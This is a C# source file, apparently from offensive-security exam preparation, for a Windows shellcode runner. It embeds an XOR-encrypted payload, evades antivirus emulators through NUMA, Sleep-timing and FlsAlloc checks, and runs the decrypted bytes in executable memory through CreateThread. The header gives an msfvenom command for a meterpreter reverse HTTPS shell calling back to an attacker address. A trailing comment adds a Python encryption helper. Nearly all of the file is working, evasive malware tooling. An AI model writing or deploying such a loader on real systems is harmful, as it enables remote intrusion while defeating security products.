/*
╔══════════════════════════════════════════════════════════════════════════════╗
║      SHELLCODE RUNNER #2 - VirtualAllocExNuma + Sleep Bypass (AV Evasion)    ║
║                            OSEP Exam Ready                                   ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  Description: Shellcode runner with heuristic/sandbox evasion                ║
║  Detection:   LOW - Evades most AV emulators                                 ║
║  Techniques:                                                                 ║
║    1. VirtualAllocExNuma - Returns NULL in AV emulator (NUMA not emulated)   ║
║    2. Sleep timing check - Detects if AV fast-forwards Sleep calls           ║
║    3. FlsAlloc check - Alternative heuristic bypass                          ║
║    4. XOR encryption - Shellcode decrypted at runtime                        ║
╚══════════════════════════════════════════════════════════════════════════════╝

COMPILATION:
  Visual Studio:  Build -> Release -> x64
  Command Line:   C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /target:exe /platform:x64 /out:runner.exe runner.cs

SHELLCODE GENERATION:
  1. Generate raw shellcode: msfvenom -p windows/x64/meterpreter/reverse_https LHOST=192.168.45.175 LPORT=443 -f raw -o payload.bin
  2. XOR encrypt using provided Python script (see bottom of file)
  3. Replace the encryptedBuf[] array below
*/

using System;
using System.Diagnostics;
using System.Runtime.InteropServices;

namespace ShellcodeRunnerEvasion
{
    class Program
    {
        // ============================================================
        // P/INVOKE DECLARATIONS
        // ============================================================
        
        [DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
        static extern IntPtr VirtualAlloc(
            IntPtr lpAddress,
            uint dwSize,
            uint flAllocationType,
            uint flProtect
        );

        [DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
        static extern IntPtr VirtualAllocExNuma(
            IntPtr hProcess,
            IntPtr lpAddress,
            uint dwSize,
            uint flAllocationType,
            uint flProtect,
            uint nndPreferred
        );

        [DllImport("kernel32.dll")]
        static extern IntPtr GetCurrentProcess();

        [DllImport("kernel32.dll")]
        static extern IntPtr CreateThread(
            IntPtr lpThreadAttributes,
            uint dwStackSize,
            IntPtr lpStartAddress,
            IntPtr lpParameter,
            uint dwCreationFlags,
            IntPtr lpThreadId
        );

        [DllImport("kernel32.dll")]
        static extern UInt32 WaitForSingleObject(
            IntPtr hHandle,
            UInt32 dwMilliseconds
        );

        [DllImport("kernel32.dll")]
        static extern void Sleep(uint dwMilliseconds);

        [DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
        static extern uint FlsAlloc(IntPtr lpCallback);

        // ============================================================
        // MEMORY CONSTANTS
        // ============================================================
        
        private const uint MEM_COMMIT = 0x1000;
        private const uint MEM_RESERVE = 0x2000;
        private const uint PAGE_EXECUTE_READWRITE = 0x40;
        private const uint PAGE_READWRITE = 0x04;
        private const uint PAGE_EXECUTE_READ = 0x20;
        private const uint INFINITE = 0xFFFFFFFF;
        private const uint FLS_OUT_OF_INDEXES = 0xFFFFFFFF;

        // ============================================================
        // XOR KEY - Change this for each payload
        // ============================================================
        
        private static byte xorKey = 0xfa;  // XOR encryption key

        // ============================================================
        // XOR ENCRYPTED SHELLCODE - Replace with your encrypted shellcode
        // ============================================================
        
        // Original shellcode XOR'd with key 0xfa
        // Use the Python script at the bottom to encrypt your shellcode
        static byte[] encryptedBuf = new byte[510] {
            // PLACEHOLDER - Replace with XOR encrypted shellcode
            // Example: if original byte is 0xfc and key is 0xfa, encrypted = 0xfc ^ 0xfa = 0x06
            0x06,0xb2,0x79,0x1e,0x0a,0x12,0x3a,0xfa,0xfa,0xfa,0xbb,0xab,0xbb,0xaa,
            0xa8,0xab,0xac,0xb2,0xcb,0x28,0x9f,0xb2,0x71,0xa8,0x9a,0xb2,0x71,0xa8,
            0xe2,0xb2,0x71,0xa8,0xda,0xb2,0x71,0x88,0xaa,0xb2,0xf5,0x4d,0xb0,0xb0,
            0xb7,0xcb,0x33,0xb2,0xcb,0x3a,0x56,0xc6,0x9b,0x86,0xf8,0xd6,0xda,0xbb,
            0x3b,0x33,0xf7,0xbb,0xfb,0x3b,0x18,0x17,0xa8,0xbb,0xab,0xb2,0x71,0xa8,
            0xda,0x71,0xb8,0xc6,0xb2,0xfb,0x2a,0x71,0x7a,0x72,0xfa,0xfa,0xfa,0xb2,
            0x7f,0x3a,0x8e,0x9d,0xb2,0xfb,0x2a,0xaa,0x71,0xb2,0xe2,0xbe,0x71,0xba,
            0xda,0xb3,0xfb,0x2a,0x19,0xac,0xb2,0x05,0x33,0xbb,0x71,0xce,0x72,0xb2,
            0xfb,0x2c,0xb7,0xcb,0x33,0xb2,0xcb,0x3a,0x56,0xbb,0x3b,0x33,0xf7,0xbb,
            0xfb,0x3b,0xc2,0x1a,0x8f,0x0b,0xb6,0xf9,0xb6,0xde,0xf2,0xbf,0xc3,0x2b,
            0x8f,0x22,0xa2,0xbe,0x71,0xba,0xde,0xb3,0xfb,0x2a,0x9c,0xbb,0x71,0xf6,
            0xb2,0xbe,0x71,0xba,0xe6,0xb3,0xfb,0x2a,0xbb,0x71,0xfe,0x72,0xb2,0xfb,
            0x2a,0xbb,0xa2,0xbb,0xa2,0xa4,0xa3,0xa0,0xbb,0xa2,0xbb,0xa3,0xbb,0xa0,
            0xb2,0x79,0x16,0xda,0xbb,0xa8,0x05,0x1a,0xa2,0xbb,0xa3,0xa0,0xb2,0x71,
            0xe8,0x13,0xad,0x05,0x05,0xa7,0xb3,0x44,0x8d,0x89,0xc8,0xa5,0xc9,0xc8,
            0xfa,0xfa,0xbb,0xac,0xb3,0x73,0x1c,0xb2,0x7b,0x16,0x5a,0xfb,0xfa,0xfa,
            0xb3,0x73,0x1f,0xb3,0x46,0xf8,0xfa,0xfb,0x41,0x3a,0x52,0xd7,0x55,0xbb,
            0xae,0xb3,0x73,0x1e,0xb6,0x73,0x0b,0xb6,0xba,0xb6,0x8d,0xdc,0xfd,0x05,
            0x2f,0xb6,0x73,0x10,0x92,0xfb,0xfb,0xfa,0xfa,0xa3,0xbb,0x40,0xd3,0x91,
            0xfa,0x05,0x2f,0xaa,0xaa,0xb7,0xcb,0x33,0xb7,0xcb,0x3a,0xb2,0x05,0x3a,
            0xb2,0x73,0x28,0xb2,0x05,0x3a,0xb2,0x73,0x3b,0xbb,0x40,0x10,0xf5,0x25,
            0x1a,0x05,0x2f,0xb2,0x73,0x3d,0x90,0xea,0xbb,0xa2,0xb6,0x73,0x18,0xb2,
            0x73,0x03,0xbb,0x40,0x63,0x5f,0x8e,0x9b,0x05,0x2f,0xb2,0x7b,0x3e,0xba,
            0xf8,0xfa,0xfa,0xb3,0x42,0x99,0x97,0x9e,0xfa,0xfa,0xfa,0xfa,0xfa,0xbb,
            0xaa,0xbb,0xaa,0xb2,0x73,0x18,0xad,0xad,0xad,0xb7,0xcb,0x3a,0x90,0xf7,
            0xa3,0xbb,0xaa,0x18,0x06,0x9c,0x3d,0xbe,0xae,0xfb,0xfb,0xb2,0x77,0xbe,
            0xde,0xe2,0x3c,0xfa,0x92,0xb2,0x73,0x1c,0xac,0xaa,0xbb,0xaa,0xbb,0xaa,
            0xbb,0xaa,0xb3,0x05,0x3a,0xbb,0xaa,0xb3,0x05,0x32,0xb7,0x73,0x3b,0xb6,
            0x73,0x3b,0xbb,0x40,0x83,0x36,0xc5,0x7c,0x05,0x2f,0xb2,0xcb,0x28,0xb2,
            0x05,0x30,0x71,0xf4,0xbb,0x40,0xf2,0x7d,0xe7,0x9a,0x05,0x2f,0x41,0x0a,
            0x4f,0x58,0xac,0xbb,0x40,0x5c,0x6f,0x47,0x67,0x05,0x2f,0xb2,0x79,0x3e,
            0xd2,0xc6,0xfc,0x86,0xf0,0x7a,0x01,0x8f,0xff,0x41,0xbd,0xe9,0x88,0x95,
            0x90,0xfa,0xa3,0xbb,0x73,0x20,0x05,0x2f
        };

        // ============================================================
        // EVASION TECHNIQUE #1: VirtualAllocExNuma Check
        // ============================================================
        
        static bool CheckNuma()
        {
            // VirtualAllocExNuma returns NULL in most AV emulators
            // because NUMA (Non-Uniform Memory Access) is not emulated
            IntPtr mem = VirtualAllocExNuma(
                GetCurrentProcess(),
                IntPtr.Zero,
                0x1000,
                MEM_COMMIT | MEM_RESERVE,
                PAGE_READWRITE,
                0
            );

            if (mem == IntPtr.Zero)
            {
                // We're in an emulator - exit gracefully
                return false;
            }
            return true;
        }

        // ============================================================
        // EVASION TECHNIQUE #2: Sleep Timing Check
        // ============================================================
        
        static bool CheckSleep()
        {
            // AV emulators often fast-forward Sleep() calls
            // We check if the actual elapsed time matches expected
            
            DateTime before = DateTime.Now;
            Sleep(2000);  // Sleep for 2 seconds
            DateTime after = DateTime.Now;
            
            double elapsed = (after - before).TotalSeconds;
            
            // If Sleep was fast-forwarded, elapsed will be < 1.5 seconds
            if (elapsed < 1.5)
            {
                return false;  // We're in an emulator
            }
            return true;
        }

        // ============================================================
        // EVASION TECHNIQUE #3: FlsAlloc Check
        // ============================================================
        
        static bool CheckFls()
        {
            // FlsAlloc (Fiber Local Storage) is often not emulated
            uint result = FlsAlloc(IntPtr.Zero);
            
            if (result == FLS_OUT_OF_INDEXES)
            {
                return false;  // Might be in emulator
            }
            return true;
        }

        // ============================================================
        // XOR DECRYPTION
        // ============================================================
        
        static byte[] DecryptShellcode(byte[] encrypted, byte key)
        {
            byte[] decrypted = new byte[encrypted.Length];
            
            for (int i = 0; i < encrypted.Length; i++)
            {
                decrypted[i] = (byte)(encrypted[i] ^ key);
            }
            
            return decrypted;
        }

        // ============================================================
        // MAIN EXECUTION
        // ============================================================
        
        static void Main(string[] args)
        {
            // === EVASION CHECK #1: VirtualAllocExNuma ===
            if (!CheckNuma())
            {
                // Exit silently - we're in an emulator
                return;
            }

            // === EVASION CHECK #2: Sleep Timing ===
            if (!CheckSleep())
            {
                // Exit silently - Sleep was fast-forwarded
                return;
            }

            // === EVASION CHECK #3: FlsAlloc ===
            if (!CheckFls())
            {
                // Exit silently - FLS not available (possible emulator)
                return;
            }

            // === DECRYPT SHELLCODE ===
            byte[] buf = DecryptShellcode(encryptedBuf, xorKey);

            // === ALLOCATE MEMORY ===
            IntPtr addr = VirtualAlloc(
                IntPtr.Zero,
                (uint)buf.Length,
                MEM_COMMIT | MEM_RESERVE,
                PAGE_EXECUTE_READWRITE
            );

            // === COPY SHELLCODE ===
            Marshal.Copy(buf, 0, addr, buf.Length);

            // === EXECUTE ===
            IntPtr hThread = CreateThread(
                IntPtr.Zero,
                0,
                addr,
                IntPtr.Zero,
                0,
                IntPtr.Zero
            );

            WaitForSingleObject(hThread, INFINITE);
        }
    }
}

/*
╔══════════════════════════════════════════════════════════════════════════════╗
║                    PYTHON XOR ENCRYPTION SCRIPT                              ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  Save this as xor_encrypt.py and run on Kali:                                ║
║  python3 xor_encrypt.py payload.bin 0xfa                                     ║
╚══════════════════════════════════════════════════════════════════════════════╝

#!/usr/bin/env python3
import sys

def xor_encrypt(input_file, key):
    with open(input_file, 'rb') as f:
        shellcode = f.read()
    
    encrypted = []
    for byte in shellcode:
        encrypted.append(byte ^ key)
    
    # Output as C# byte array
    print(f"// XOR Key: 0x{key:02x}")
    print(f"// Original size: {len(shellcode)} bytes")
    print(f"static byte[] encryptedBuf = new byte[{len(encrypted)}] {{")
    
    for i in range(0, len(encrypted), 15):
        chunk = encrypted[i:i+15]
        hex_str = ','.join([f'0x{b:02x}' for b in chunk])
        if i + 15 < len(encrypted):
            print(f"    {hex_str},")
        else:
            print(f"    {hex_str}")
    
    print("};")

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print(f"Usage: {sys.argv[0]} <input_file> <xor_key_hex>")
        print(f"Example: {sys.argv[0]} payload.bin 0xfa")
        sys.exit(1)
    
    input_file = sys.argv[1]
    key = int(sys.argv[2], 16)
    xor_encrypt(input_file, key)
*/
